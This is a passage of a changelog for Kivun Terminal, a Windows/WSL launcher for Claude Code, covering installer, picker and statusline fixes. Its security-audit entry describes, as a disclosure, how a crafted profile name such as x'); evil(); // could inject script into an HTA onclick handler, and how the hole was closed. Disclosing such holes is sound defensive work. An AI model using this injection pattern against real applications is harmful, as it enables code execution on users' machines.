WSL not available -> offering elevated wsl --install   ← loops
```

Root cause: the **detection probe** still used bare `wsl`, which (like the
install step before v1.4.17) can't be launched from the 32-bit installer due to
WOW64 redirection — so it returned `exit=error` regardless of whether WSL was
installed, and the installer concluded "missing" on every launch.

- `installer/Kivun_Terminal_Setup.nsi` now runs the detection probe through the
  same **`$WINDIR\Sysnative\wsl.exe`** path the install step uses (falling back
  to `System32` on 32-bit Windows). It treats WSL as present if **either**
  `wsl --status` or `wsl --version` exits 0, so a freshly installed WSL — or any
  WSL build that exposes only one of those subcommands — is detected correctly
  and the loop is broken. Both subcommands are non-interactive, so a PC without
  WSL still returns promptly instead of hanging on the bare-`wsl` install prompt.

## [1.4.17] - 2026-06-08

### Fixed — automatic WSL install "did not start" on PCs without WSL (32-bit installer couldn't launch wsl.exe)

On a clean PC that did not have WSL, the installer correctly detected WSL was
missing, offered to install it, but then the elevated `wsl --install` **"did not
start"** — even when the user ran the installer as Administrator. A real-PC log
showed it wasn't a permissions or policy problem at all:

```
wsl --version exit=error          (empty output — the process never launched)
Elevated wsl --install did not start (UAC declined or blocked by policy)
```

Root cause: the installer is **32-bit**, so `"$WINDIR\System32\wsl.exe"` is
subject to **WOW64 file redirection** → `SysWOW64\wsl.exe`, which doesn't exist.
(An old comment claimed wsl.exe was excluded from redirection; the log proves it
isn't.) So `ShellExecuteEx` had nothing to launch and silently failed — running
as admin couldn't help because it was a path problem, not a privilege one. The
user's own 64-bit terminal reaches `wsl.exe` fine.

- `installer/Kivun_Terminal_Setup.nsi` now launches the elevated `wsl --install`
  via the **`Sysnative`** alias (`$WINDIR\Sysnative\wsl.exe`), the documented way
  for a 32-bit process to reach the real 64-bit System32 binary, falling back to
  `System32` on 32-bit Windows. So one-click WSL install actually starts. The
  detection probe is unchanged (it already reaches WSL correctly once installed,
  via the WindowsApps execution alias).

## [1.4.16] - 2026-06-08

### Fixed — Claude install no longer drops to a "run this by hand" dialog on a transient blip

The Claude Code install (both the installer's step and the launcher's runtime
install) fetched Anthropic's `install.sh` with a bare `curl -fsSL` and **no
retry**. A single transient network hiccup made it fail straight through to the
MessageBox that tells the user to run the install command manually in WSL — which
read like a "policy denied the install" block even though it was just our own
fallback dialog.

- `installer/Kivun_Terminal_Setup.nsi` and `payload/kivun-install-claude.sh` now
  fetch `install.sh` with `curl --retry 5 --retry-all-errors --retry-delay 2
  --connect-timeout 30`, so transient failures auto-recover instead of surfacing
  the manual-command dialog. (This is the WSL/Linux counterpart of the curl
  resilience added to the Windows Launchpad CLI; the schannel `close_notify`
  issue does not apply here because WSL's curl uses OpenSSL.)
- The remaining last-resort MessageBox now leads with "this is usually temporary —
  click OK and re-run," so users are no longer told to run a command by hand as
  the first response to a blip.

## [1.4.15] - 2026-06-03

### Fixed — "WSL not installed" abort left no log and used a fragile probe

A customer's install aborted at the WSL check with no evidence on disk. The
verdict (WSL genuinely not installed — only the legacy `wsl.exe` stub present)
was correct, but the installer was neither diagnosable nor as helpful as it
could be.

- **Install logging (new).** The installer now writes
  `%LOCALAPPDATA%\Kivun-WSL\install-log.txt`, created in `.onInit` *before* any
  section can abort, so a WSL-detection failure always leaves a Windows-side log
  (previously the only logs were inside WSL at `/tmp/kivun-*.log`, which don't
  exist until WSL works). Mirrors the launcher's existing logging.
- **Reliable WSL probe.** Replaced `wsl --status` with
  `cmd /c wsl --version < nul` (the verb + `< nul` stdin guard the launcher
  already trusts — `payload/kivun-terminal.bat`), and captures the exit code and
  output to the log. On a legacy WSL stub this records the usage text instead of
  silently discarding it.
- **Installs WSL for the user (was: told them to do it manually).** When WSL is
  missing the installer now offers (info dialog, OK/Cancel) to install it, and
  on OK runs Microsoft's built-in `wsl --install` itself. Installing WSL
  unavoidably needs admin + a reboot, so we keep the installer per-user and
  elevate **only** the signed Microsoft `wsl.exe` via a single UAC prompt — no
  PowerShell, no cmd wrapper, no elevating the whole installer (so $LOCALAPPDATA
  / HKCU writes stay correct per SECURITY #10). After it finishes the user
  reboots and re-runs to complete Ubuntu/Konsole/Claude. The real 64-bit
  `wsl.exe` is resolved via `$WINDIR\Sysnative` (NSIS is a 32-bit process).
- **Graceful fallbacks.** If the user cancels, or the UAC prompt is declined /
  blocked by org policy (`ExecShellWait` errors), the installer shows clear
  manual steps and the log path instead of pretending — never a silent failure.
- `RequestExecutionLevel user` is unchanged; only `wsl.exe` elevates.

### Changed — version bump

- `VERSION`, `installer/Kivun_Terminal_Setup.nsi`
  (`PRODUCT_VERSION`/`VIProductVersion`/`FileVersion`), `README.md` badge, and
  the `docs/` headers — 1.4.14 → 1.4.15.

## [1.4.14] - 2026-05-27

### Fixed — picker always opens with Opus as the default model

The Default profile now never persists the model selection. Previously, if a
user launched with Sonnet, the Default profile saved `model: "sonnet"` and the
picker would silently open on Sonnet next time — even though the user never
asked for Sonnet to be the permanent default.

- `captureDialogToProfile`: when saving the Default profile, always writes
  `"opus"` for the model field regardless of what was selected at Launch time.
- `applyProfileToDialog`: when loading the Default profile, always sets the
  model radio to Opus regardless of what is stored.
- Named project profiles are unaffected and continue to remember their own
  model as an explicit per-project choice.
- Applied to `payload/folder-picker.hta`.

### Changed — version bump

- `VERSION` — 1.4.13 → 1.4.14.
- `installer/Kivun_Terminal_Setup.nsi` — `PRODUCT_VERSION` / `VIProductVersion`
  / `FileVersion` → 1.4.14 / 1.4.14.0.
- `docs/README.md`, `docs/README_INSTALLATION.md`, `docs/CREDENTIALS.txt`,
  `docs/SECURITY.txt`, `docs/TROUBLESHOOTING.md` — version header bumps.
- `README.md` — badge cachebust → `cb=v1.4.14`.

## [1.4.13] - 2026-05-26

### Changed — a second launch now opens a new TAB instead of closing the open window

Launching Kivun while a Kivun Konsole was already open **killed the existing
window without warning** and opened a fresh one, so you couldn't work on two
projects at once. The culprit was a `pkill -x -u <uid> konsole` in
`payload/kivun-launch.sh` meant to clear *zombie* windows from failed launches
that also closed live sessions.

Now, when a Kivun window is already open, a new launch **adds a tab to it**
(opening in the folder you picked) and leaves your existing session untouched.

- **Removed the `pkill`.** Existing windows are never closed.
- **Managed per-user D-Bus session bus.** WSLg provides no session bus, so the
  launcher starts a tiny reusable one (`dbus-daemon`, already on Ubuntu) at
  `$XDG_RUNTIME_DIR/kivun-bus` and persists its address, so each launch — a
  separate `wsl` invocation — can find the running Konsole.
- **Tabs via Konsole's D-Bus API.** `konsole --new-tab` does not reliably
  attach to a running instance under WSLg (it falls back to a new window), so
  the launcher calls `org.kde.konsole.Window.newSession(profile, directory)`
  to create the tab in the chosen folder, then `Session.runCommand` to start
  Claude in it. Verified on Konsole 23.08.5 / WSLg.
- **Safe fallback.** If no reachable Konsole is found (e.g. first launch, or a
  window started by an older version), it opens a normal new window — still
  never closing anything.
- **New `KIVUN_TABBED` config toggle** (default `on`). Set `KIVUN_TABBED=off`
  in `config.txt` for a separate window per launch.
- **Tabs are named by project.** The Konsole profile's tab title changed from a
  static `Kivun Terminal` to `%d` (current-directory basename), so each tab/window
  shows its project folder (e.g. `gvSIG`) instead of all reading "Kivun Terminal".
- **Tab profile fix.** Konsole's D-Bus `newSession` matches the profile *Name*
  (`Kivun Terminal`), not the filename (`KivunTerminal`) the CLI `--profile` uses;
  passing the filename silently fell back to the black Built-in scheme, so tabs
  opened black. Now passes the Name and tabs get the light-blue Kivun theme.

## [1.4.12] - 2026-05-24

### Fixed — native Linux Claude no longer skipped when a Windows Claude is on PATH

WSL appends the Windows PATH, so a user who has Claude installed on Windows (npm: `/mnt/c/Users/<name>/AppData/Roaming/npm/claude`) had that binary show up in `command -v claude` inside Ubuntu. Both the installer and the launcher treated that as "Claude is installed" and **skipped installing the native Linux Claude** — after which the launcher drove the Windows binary through WSL. That can open Konsole but fail to render the interactive TUI (terminal opens, Claude never appears). Reported on a real machine where Claude resolved to the Windows npm path.

Aligned all three Claude-detection sites to **native-only** (reject `/mnt/*`), matching what `kivun-claude-bidi/lib/resolve-claude-bin.js` already does:

- **`installer/Kivun_Terminal_Setup.nsi` (`SEC_CLAUDE`) detection** — `command -v claude` → `command -v claude | grep -q -v ^/mnt/`. A Windows-only Claude no longer counts; native install proceeds.
- **`installer/Kivun_Terminal_Setup.nsi` (`SEC_CLAUDE`) install** — dropped `-u root`. The official installer writes to `$HOME/.local/bin`; as root that was `/root/.local/bin`, unusable by the normal launcher user. Now runs as the default user (matching the launcher's own runtime install), landing Claude in a slot the resolver checks. The npm fallback still installs system-wide.
- **`payload/kivun-terminal.bat` presence gate** — the login-shell fallback `command -v claude` likewise now rejects `/mnt/*`, so the runtime safety-net install isn't skipped by a Windows Claude.

No behavior change for users who already have a native Linux Claude (`~/.local/bin`, `/usr/local/bin`, `/usr/bin`) — those are detected first, exactly as before.

## [1.4.11] - 2026-05-24

### Fixed — desktop shortcut + right-click no longer lost on a partial install

A user on a fresh install reported the desktop icon appeared but the "Open with Kivun Terminal" folder right-click menu did not. Two root causes in `installer/Kivun_Terminal_Setup.nsi`:

- **Section ordering.** `SEC_SHORTCUT` and `SEC_RCLICK` ran *last*, after the `SEC_WSL` / `SEC_KONSOLE` (~300 MB Konsole download) / `SEC_CLAUDE` sections. Any `Abort` in those (apt failure, user clicks Cancel, no internet) stopped the whole install before the shortcut/right-click sections ever ran. Moved both to run **immediately after `SEC_CORE`** and before the failure-prone sections. They only touch local files (already written by Core) and HKCU, so they can't fail.
- **Right-click was opt-in.** `SEC_RCLICK` was marked `/o` (unchecked by default), so users who didn't tick it on the components page never got the context menu the welcome page advertises as a headline feature. Now **default-on**.

### Fixed — installer version label stuck at 1.2.4

`PRODUCT_VERSION` was hardcoded `"1.2.4"` in the `.nsi` while `VERSION` had advanced to 1.4.10. CI builds with `makensis` and does **not** inject the version, so every release since 1.2.4 shipped an installer that labeled itself "Kivun Terminal v1.2.4" (welcome page, Add/Remove Programs, finish page). Synced `PRODUCT_VERSION`, `VIProductVersion`, and `FileVersion` to the real version, and bumped the current-version header stamps in `docs/` (CREDENTIALS, SECURITY, README, README_INSTALLATION, TROUBLESHOOTING).

### Changed — finish-page checkboxes default to unchecked

"Launch Kivun Terminal now" and "View Quick Start Guide" on the finish page are now **unchecked by default** (`MUI_FINISHPAGE_RUN_NOTCHECKED`, `MUI_FINISHPAGE_SHOWREADME_NOTCHECKED`). Clicking Finish no longer auto-launches anything unless the user opts in. The right-click integration is deliberately *not* among the defaulted-off options — only genuinely-optional convenience actions are unchecked.

### Note — coexistence with the sister ClaudeCode Launchpad CLI

Separately fixed in the sister repo `noambrand/kivun-terminal` (not part of this tag): its installer was deleting *this* product's `Kivun Terminal.lnk` desktop shortcut and `KivunTerminal` right-click registry keys as "legacy cleanup," wiping them whenever it ran. With that removed, both products now coexist — distinct install dirs (`Kivun-WSL` vs `Kivun`), ARP keys, and context-menu namespaces.

## [1.4.10] - 2026-05-18

### Added — statusline reasoning-effort field + opt-in extras

The bottom-of-session statusline (`payload/statusline.mjs`, internal version bumped v2.1 → v2.2) now surfaces the reasoning effort level (low/medium/high/max) that Claude Code 2.1.x supports via `/effort`. Inspired by [jftuga/claude-statusline](https://github.com/jftuga/claude-statusline), which also exposes session cost, cache tokens, and tokens/minute — those land here as **opt-in** fields so the bar stays clean for users who don't want them.

#### `payload/statusline.mjs`

- **New default field `effort:<level>` on line 1**, magenta, placed right after the model name. Three-tier resolution chain in `readEffort()`:
  1. `d.effort.level` from the JSON Claude Code pipes to the statusline. Forward-compat for [anthropics/claude-code#40261](https://github.com/anthropics/claude-code/issues/40261) (request to expose effort on the statusline payload) — still open as of 2026-05, also tracked under #38476, #31415, #27747.
  2. `CLAUDE_CODE_EFFORT_LEVEL` env var. Useful as an explicit override per shell.
  3. `effortLevel` key from `~/.claude/settings.json`. Picks up the user's saved default. **Known gap:** stale on mid-session `/effort` overrides — Claude Code doesn't rewrite `settings.json` when the user toggles effort during a session, so the statusline will show whatever was set at startup. Upstream limitation; no workaround until Anthropic ships #40261.

  If none of the three resolve, the field is hidden (cleaner than rendering a misleading `auto` placeholder).

- **Three opt-in fields, off by default** — each gated by a single env var matched by `truthy()` (`1`/`true`/`yes`/`on`):
  - `KIVUN_SL_COST=1` — renders `$X.XX` from `d.cost.total_cost_usd` in green.
  - `KIVUN_SL_CACHE=1` — renders `cache:<N>` (sum of `cache_read_input_tokens` + `cache_creation_input_tokens`, formatted as M/K/raw) in blue.
  - `KIVUN_SL_TPM=1` — renders `tpm:<output_tokens_per_minute>` in cyan, suppressed when session duration is under 5 s to avoid noisy short bursts.
- **No installer changes.** Env vars beat `config.txt` keys here because adding `STATUSLINE_*` to `config.txt` would have meant touching `kivun-launch.sh`, `install.sh`, `mac/_archive/scripts/postinstall`, `installer/Kivun_Terminal_Setup.nsi`, and three READMEs. Env vars require touching zero of those — `export KIVUN_SL_COST=1` in `.bashrc` and the field appears. Trade-off: less discoverable than a commented-out line in `config.txt`; documented in `docs/TROUBLESHOOTING.md` to compensate.
- **Imports added:** `fs`, `path`, `os` (needed for the `settings.json` fallback read). First time the file has imports — it was previously pure-stdin with no Node built-ins.

#### Verification before tag

Smoke-tested on Windows with Node 24.12.0:
- Test 1 (baseline, no env, no JSON effort) → falls back to `effortLevel` in `~/.claude/settings.json` (this machine had `"xhigh"`), correctly rendered `effort:xhigh`. Confirms the settings.json branch.
- Test 2 (`effort.level: "high"` in JSON) → renders `effort:high`, JSON branch wins as designed.
- Test 3 (`CLAUDE_CODE_EFFORT_LEVEL=medium`, no JSON effort) → renders `effort:medium`, env beats settings.json.
- Test 5 (all three opt-in env vars set) → `cache:2K` blue, `tpm:2000` cyan, `$0.12` green all rendered on line 1.
- Test 6 (malformed stdin) → existing `statusline: parse error` handler unchanged.

#### Out of scope

- No changes to `config.txt`, `kivun-launch.sh`, `install.sh`, `postinstall`, `installer/Kivun_Terminal_Setup.nsi`. Same statusline change also ships in the sister repo `noambrand/kivun-terminal` (ClaudeCode Launchpad CLI v2.6.5) — released same day.

## [1.4.9] - 2026-05-08

### Security fixes from internal audit

A security audit of the v1.4.8 codebase surfaced two HIGH-severity issues in the picker (both reachable via a malicious `profiles.json`) plus one MEDIUM in the BiDi wrapper. All fixed in this release.

#### Fixed (HIGH)

- **`payload/folder-picker.hta` — JScript injection via profile chip onclick (audit #2).** v1.4.1–v1.4.8's `populateProfileChips()` HTML-escaped profile names with `&#39;` for the single quote, then interpolated them into `onclick="switchToProfile('NAME')"`. IE/HTA HTML-decodes attributes **before** evaluating the JS, so `&#39;` becomes `'` again and a profile name like `x'); evil(); //` survives the escape and runs as JScript with full ActiveX privileges. Fixed by passing a profile **index** (a literal integer, no interpolation risk) and looking up the name from trusted state inside a new `switchToProfileByIndex()` handler.
- **`payload/folder-picker.hta` — `WshShell.Run` trusted attacker-controllable URL in update banner (audit #3).** v1.4.6's update-check feature interpolated GitHub's `browser_download_url` into `onclick="openUpdateUrl('URL')"`. Two layers of risk: (a) `escapeHtml` did not escape `'` (only `<`, `>`, `&`, `"`), so a hostile JSON response with `'` in the URL could break out of the JS string; (b) under a corp-MITM root CA, the JSON itself can be rewritten to point `browser_download_url` at any URL and ride the user's click into arbitrary download/run. Fixed two ways: (1) URLs are now stashed in module-scope `__pendingReleaseUrl`/`__pendingDownloadUrl` and the click handlers (`openLatestRelease()`, `openLatestDownload()`) read them from there — no string interpolation; (2) new `isTrustedUpdateUrl()` allowlists the URL prefix to `https://github.com/noambrand/kivun-terminal-wsl/`, `https://api.github.com/repos/noambrand/kivun-terminal-wsl/`, and `https://objects.githubusercontent.com/` (GitHub's release-asset CDN); anything else is silently rejected.

#### Fixed (MEDIUM)

- **`kivun-claude-bidi/lib/resolve-claude-bin.js` — `KIVUN_CLAUDE_BIN` validation (audit #4).** The env-var override for the claude binary path was passed through to `node-pty` spawn unchecked. A profile env-var `KIVUN_CLAUDE_BIN=/tmp/evil` would silently run that binary as if it were claude. Added `isAllowedClaudeBinPath()` that requires the path to (a) resolve under one of `~/.local/bin`, `~/.nvm`, `~/.bun`, `/usr/local/bin`, `/usr/bin`, `/opt`, `/snap`, and (b) be executable (`fs.accessSync(p, X_OK)`). Untrusted paths fall through to standard discovery rather than failing loudly, so malicious profile env can't even DoS the wrapper.

#### Not fixed in this release (deferred)

- **MEDIUM #5 — synchronous WinHttp call hangs picker UI ≤ 5 s on hostile networks.** The 5-second timeout caps worst-case unresponsiveness; converting to async (`http.Open(..., true)` + `onreadystatechange`) is invasive in HTA and not worth destabilising a working feature for a soft-DoS. Marked as known limitation.
- **MEDIUM #6 — quote/space injection if `installDir` contains `"` or `&`.** Theoretical; NTFS forbids `"` in paths, so unreachable in practice.

#### Confirmed clean (negative findings)

- ✅ `npm audit` on `kivun-claude-bidi`: 0 vulnerabilities
- ✅ No hardcoded secrets — `docs/CREDENTIALS.txt` is documentation, not key material
- ✅ Bash launchers correctly double-quote all user paths
- ✅ NSIS installer is `RequestExecutionLevel user` (per-user); no DLL search-order hijacking
- ✅ Linux launcher's `printf %q` hardening of `CLAUDE_FLAGS` is correct
- ✅ `:ADDENV` regex validates env-var keys before WSLENV propagation


## [1.4.8] - 2026-05-08

### Doc/version consistency sweep across bundled .txt and .md files

User feedback: *"the txt has the old version noted, all txt should have the updated txt version number to prevent confusion. every release needs to check consistency for all documents and github notes on read me and release notes."*

- **`docs/CREDENTIALS.txt`** — header bumped from `Kivun Terminal v1.1.1` to `v1.4.8`. Stale since v1.2.0.
- **`docs/SECURITY.txt`** — header bumped from `Kivun Terminal v1.1.1` to `v1.4.8`. Same drift.
- **`docs/README.md`** — title bumped `v1.4.3` → `v1.4.8`; the comparison row at line 75 bumped from `Launchpad CLI v2.4.2 | Kivun Terminal v1.4.3` to `v2.6.3 | v1.4.8`; "What's new" section header bumped to v1.4.8 with new bullets summarising v1.4.4–v1.4.7 (collapsible Advanced, sticky `--continue` fix, in-picker update check).
- **`docs/README_INSTALLATION.md`** — title bumped `v1.4.3` → `v1.4.8`.
- **`README.md`** — version cachebust query string `cb=v1.4.7` → `v1.4.8` so shields.io re-fetches version + downloads badges.
- **`payload/folder-picker.hta`** — `FALLBACK_VERSION = "1.4.7"` → `"1.4.8"`.

### Process change

Going forward: every release scans `git ls-files` for stale version refs (any `v1.X.Y` older than the upcoming tag) in `*.txt` and `*.md` files BEFORE the tag is pushed. CI doesn't enforce this yet — it's a manual checklist item until a workflow validates it. The reason this slipped on v1.4.7: I bumped `VERSION` and `docs/CHANGELOG.md` at release time but never grep'd the rest of the tree.


## [1.4.7] - 2026-05-08

### Bigger collapsed window so the update banner doesn't cause scrollbars

User feedback right after v1.4.6 shipped: the new update-banner pushed the picker content past the 615 px collapsed-window floor, triggering vertical scrollbars and pushing the Launch button below the fold. *"the window needs to be a little higher, like the button size times 1.5 so no scroll bars show"*.

- **`payload/folder-picker.hta`** — collapsed-window floor and initial `resizeTo` bumped from 615 px to 690 px (≈ +75 px, roughly 1.5 × the Launch button height). Both the initial `window.resizeTo(1040, 690)` and the `if (h < 690) h = 690;` clamp inside `autoSizeToContent()` were updated. No effect when Advanced is expanded — that branch already sized to actual content height.


## [1.4.6] - 2026-05-08

### Update-available banner in the picker + cross-table fix

User feedback after v1.4.5: *"in github the table needs update… בדף html של ה folder picker היה רצוי שיהיה בדיקה האם יש גרסה חדשה זמינה עם כפתור להורדה ועדכון לגרסה האחרונה"* — wanted (a) the comparison table in the README to stay accurate vs the sister Launchpad CLI repo, and (b) the picker to detect when a newer release is available and offer one-click download.

- **`payload/folder-picker.hta`** — new yellow banner at the top of the picker (above the profile chip row) that reads *"🆕 Update available: vX.Y.Z (you have vA.B.C) — release notes — [Download vX.Y.Z]"*. Banner appears only when `compareVersions(latestTag, installed) > 0`. Hidden by default; rendered only after a successful API check. Has a `✕` dismiss button (hides until next launch) and a "release notes" link to the GitHub release page. The `Download` button shells out via `WSHShell.Run` to the asset URL — opens in the user's default browser, which starts downloading `Kivun_Terminal_Setup.exe` immediately.
- **`payload/folder-picker.hta`** — new helpers: `readInstalledVersion()` (reads `installDir\VERSION`, falls back to a hardcoded `FALLBACK_VERSION = "1.4.6"` if missing — older installs that predate the file write); `compareVersions(a, b)` (numeric tuple compare, handles `1.4.6` vs `1.4.10` correctly); `checkForUpdate()` (synchronous `WinHttp.WinHttpRequest.5.1` GET against `https://api.github.com/repos/noambrand/kivun-terminal-wsl/releases/latest` with 5 s timeouts, picks the asset matching `/^Kivun_Terminal_Setup\.exe$/i`). All errors (offline, GitHub down, rate-limited, antivirus blocking the COM call, malformed JSON) are swallowed silently — the banner just doesn't appear. The check is deferred via `setTimeout(checkForUpdate, 100)` from `init()` so the picker renders before the sync HTTP call blocks the UI thread.
- **`README.md`** — comparison table at line 60 corrected. Pre-v1.4.6 it claimed Launchpad CLI didn't have named profiles (❌); the sister project shipped them in v2.6.0. Both columns now read `✅` with their respective release tags, keeping the cross-repo comparison honest.

### Why the version-fallback dance

The picker reads `VERSION` from `installDir` to know what's installed. v1.2.x installs predate the `VERSION` file (the `.nsi` started writing it in a later release), so on those machines the file is missing and `readInstalledVersion()` falls back to `FALLBACK_VERSION` baked into the HTA at build time. That's not a true reflection of what's installed (it'll match the picker version, not the original installer version), but it's the best we can do without a registry probe — and on those legacy machines, the picker file is whatever shipped most recently anyway, so the fallback usually agrees with the actual install. v1.4.6+ writes `VERSION` reliably, so this drift only affects the upgrade window.


## [1.4.5] - 2026-05-07

### Collapse Advanced section in picker + fix sticky `--continue` bug

> Note: v1.4.4 was tagged earlier the same day but the version bump landed after the tag, so the CI's `VERSION matches tag` check failed and no installer was attached. v1.4.5 supersedes it.

User feedback after v1.4.3: the picker presented model / flags / startup-cmds / env-vars as five visible sections — overwhelming for first-time users — and a separate report that right-clicking a folder via the desktop shortcut crashed Claude with `No conversation found to continue` even though the user hadn't asked for `--continue`.

- **`payload/folder-picker.hta`** — sections 3 (Claude flags), 4 (startup slash commands), 5 (environment variables) wrapped in a collapsible `<div id="advanced-body">` toggled by a single button labelled `▶ Advanced options — click to show model, flags, startup slash commands, env vars`. Default state is collapsed regardless of profile content. Window opens at a compact 615 px and grows to fit content when the toggle is clicked (`autoSizeToContent` switches between fixed 615 px collapsed and dynamic `scrollHeight + 60` expanded; HTA's scrollHeight measurement is unreliable when content is `display:none`, so the collapsed branch hardcodes the value rather than measuring).
- **`payload/folder-picker.hta`** — new `composeFlagsForConfig()` helper used in the `writeFlagsToConfig` call. It excludes `--continue` and `--resume` (the two values from the `flag-conv` radio group). `composeFlags()` still includes them for the live preview and the actual launch. The reason: right-click "Open with Kivun Terminal" reads `CLAUDE_FLAGS` from `config.txt` and runs `claude` with those flags in the chosen folder; if a previous picker session set `flag-conv=Continue last`, the resulting `CLAUDE_FLAGS=--continue` line poisoned every right-click launch on a folder with no prior session. Conversation flags are now per-launch only — they affect the current click but never become sticky.

### How the `--continue` bug surfaced

User picked "Continue last" once in the picker, then later right-clicked a different folder via the Kivun shortcut. Konsole opened, Claude printed `No conversation found to continue`, and exited. The bash launcher correctly word-split the flags, so the regression was entirely in `composeFlags()` writing conversation state to a global config file shared with the right-click code path. Previous picker work (v1.4.0–v1.4.3) treated CLAUDE_FLAGS as the source of truth for "what flags this user wants" — that mental model breaks when one of those flags is per-session by definition.


## [1.4.3] - 2026-05-06

### Three picker fixes from continued user testing

User feedback after v1.4.2: *"still the defualt is --effort low"*, *"unser Custom: that is what is writes as a placeholder, hate it"*, and the standing *"i see no profile"* concern about chip rendering.

- **`payload/folder-picker.hta`** — `populateProfileChips` rewritten to build chip HTML as a single `innerHTML` string with inline `onclick="switchToProfile('Name')"` attributes. v1.4.1's `createElement + .onclick =` pattern works on STATIC elements (the existing flag chips) but is unreliable on DYNAMICALLY created buttons under HTA / mshta — handlers sometimes don't fire even though the button renders. innerHTML construction sidesteps this by letting IE parse the attribute string into a real onclick handler at render time. Profile name escaping: HTML entities for `& < > "` plus `&#39;` for the single quote we use to delimit the JS string literal in the onclick attribute.
- **`payload/folder-picker.hta`** — new `scrubDeprecatedFlags(profile)` runs on every `loadProfiles()` call. Right now it just strips `--effort low` from `customFlags` (v1.4.2 dropped the chip but didn't touch persisted profile data; users with `CLAUDE_FLAGS=--effort low` in config.txt before v1.4.0 had it migrated into the Default profile and would still see it after the chip removal). The scrub also persists via `saveProfiles()` so the cleanup runs once, not forever. Migration path also runs the scrubber so a stale config.txt doesn't seed a fresh profile with the same junk.
- **`payload/folder-picker.hta`** — Custom flags textbox `placeholder` attribute emptied. v1.3.0–v1.4.2 said *"Click chips above, or type any flags here verbatim"* — user reported they hate it. Empty placeholder is the safest default; the help text below the input still explains what the field does.

### Why the chip-rendering bug didn't catch in CI

Static-lint verifies the JS functions exist and basic invariants hold (`maskEnvValues=true`, `parseEnvVars` present, etc.) but doesn't actually run the HTA — IE COM + Windows runner setup is significant overhead for one widget choice. Project memory `project_kivun_picker_features.md` already warned about HTA event-handler quirks but the warning was specifically about `<select> onchange`; it didn't generalize to "all dynamically-created elements." Memory updated implicitly through this changelog entry; for v1.4.4+ work, treat ANY dynamically-created HTA element with a JS-attached event handler as suspect, and prefer innerHTML construction with inline onclick attributes.


## [1.4.2] - 2026-05-06

### Drop "Low effort" chip from the picker

User feedback: *"you put effort low as a default? use high"*. The chip was a visible suggestion in the flag-chips row (alongside Hebrew, Concise, Step-by-step, Tests, etc.); even though it required a click to activate, presenting "Low effort" as a one-click suggestion read as endorsement of the lazy-Claude path.

- **`payload/folder-picker.hta`** — removed `chip-effort-low` from both the `bindChips` template list and the HTML chip row. `chip-effort-high` (`+ High effort`) remains. The `--effort low` regex still appears in `replaceablePatterns` so the High chip continues to replace any prior `--effort X` value rather than appending — meaning a user who had `--effort low` saved in a profile won't see it duplicated when they click `+ High effort`. Power users who want low-effort runs can still type `--effort low` into the Custom flags field manually; the chip just stops suggesting it.


## [1.4.1] - 2026-05-06

### Fix: profile bar uses chip buttons, not `<select>` dropdown

v1.4.0 shipped the profile bar with `<select id="profile-select" onchange="onProfileChange()">`. Project memory `project_kivun_picker_features.md` (originating session: dfa960fd-cc96-4356-a34d-0649fa667826) explicitly warned against this — the user previously reported that `<select onchange>` doesn't fire reliably under HTA/IE-mode mshta, and the fix for the model-selection UI was to switch to radios. I made the same mistake here. User immediately spotted it: *"are you sure a dropdown will even work on the html? we had issues before"*.

- **`payload/folder-picker.hta`** — replaced the profile `<select>` + `onchange` handler with a horizontal row of chip-style `<button>` elements, one per saved profile. The active profile gets `.active` styling (blue background, white text). Each chip's `onclick` is bound via a closure (IIFE captures the profile name so the iteration variable doesn't collapse to the last value — a JScript ES3 trap). The new flow: click any chip → outgoing profile auto-saves → incoming profile loads → row re-renders so the active highlight moves. The "Save As…" button is renamed `+ New` for visual parity with the chip aesthetic. `Rename` and `Delete` buttons unchanged.
- **Why chips and not radios** — model selection has 4 fixed options (Default/Opus/Sonnet/Haiku) which suit radios. Profile names are user-defined and the count grows over time; radios become unwieldy past ~5 options. Chips scale to ~10–15 profiles before wrapping to a second row, and they read as "click to switch" rather than "select then submit," which matches what the action actually does.
- **JScript closure pattern** — `for (var i = 0; i < profiles.length; i++) { btn.onclick = function() { switchToProfile(profiles[i].name); } }` is the wrong pattern in ES3: by the time the click fires, `i` has incremented to `profiles.length`, so every chip switches to the same (out-of-bounds) profile. The fix is an IIFE: `(function(name) { btn.onclick = function() { switchToProfile(name); }; })(profiles[i].name)`. The flag-chip code at line 532 already uses this pattern; profile chips now do too.

### Migration

No data migration. `profiles.json` schema is unchanged. Existing v1.4.0 installs (if any) — the picker just renders chips instead of a dropdown when reopened. No reinstall is required to fix existing `profiles.json`; only the picker UI needs the new HTA.


## [1.4.0] - 2026-05-06

### Named profiles in the folder picker (+ env vars + masked preview)

The picker dialog grows a **profile bar** at the top so users with multiple projects can save folder + model + flags + startup commands + env vars as named combos and switch between them with a dropdown. Inspired by — but not copied from — talayash/claude-terminal (MIT, Tauri+React stack); transcribed schema, no shared code.

- **`payload/folder-picker.hta`** — new top-of-dialog profile bar (`<select>` + Save As / Rename / Delete). New section §5 for `KEY=VAL` environment variables (one per line, `#` comments allowed). Resolved-command preview rebuilt: now shows the full `$ claude <flags>` line plus secondary lines for startup-cmds (`↳ then types: …`) and env-vars (`↳ with env (masked): KEY=…(set), …`). Env values are **masked by default** for screenshot safety; an `👁 show values` toggle next to the §5 label reveals them. Profiles persist to `%LOCALAPPDATA%\Kivun-WSL\profiles.json`. First-run migration: a missing `profiles.json` is seeded from the legacy `CLAUDE_FLAGS=` line in `config.txt` so existing users don't lose pinned flags.
- **`payload/kivun-terminal.bat`** — reads `%LOCALAPPDATA%\Kivun-WSL\kivun-env.txt` (written by the picker on Launch) before invoking WSL. Each `KEY=VAL` is set as a cmd.exe env var via the new `:ADDENV` subroutine, and the keys are appended to `WSLENV` so they cross the Windows→WSL boundary. Subroutine pattern (vs. inline assignment in a `for /f` loop) avoids needing `setlocal enabledelayedexpansion`.
- **`linux/kivun-launch.sh`** — mirrors env-var sourcing from `~/.config/kivun-terminal/kivun-env.txt`. Uses a `while read` loop with `export "$key=$val"` (NOT `source`) so user-provided values are treated as literal strings — `source` would re-evaluate `$(…)` and backticks in values, recreating the same RCE class the existing `CLAUDE_FLAGS` `printf %q` hardening guards against. KEY validation (`[A-Za-z_][A-Za-z0-9_]*`) is duplicated Linux-side because hand-edited files don't go through the picker's validation.

### Why this isn't a config.txt schema change

`config.txt` keeps the BiDi tunables and language settings. Profiles for **flags / model / conv / startup / env** move to `profiles.json` because (a) the picker dialog is now the canonical UI for those fields and (b) profile switching is a runtime action that doesn't fit the load-once `config.txt` schema. The legacy `CLAUDE_FLAGS=` line is still written by the picker on Launch for backwards compatibility with anything that scrapes `config.txt` externally, but `profiles.json` is the source of truth from v1.4.0 onwards.

### Edge cases handled

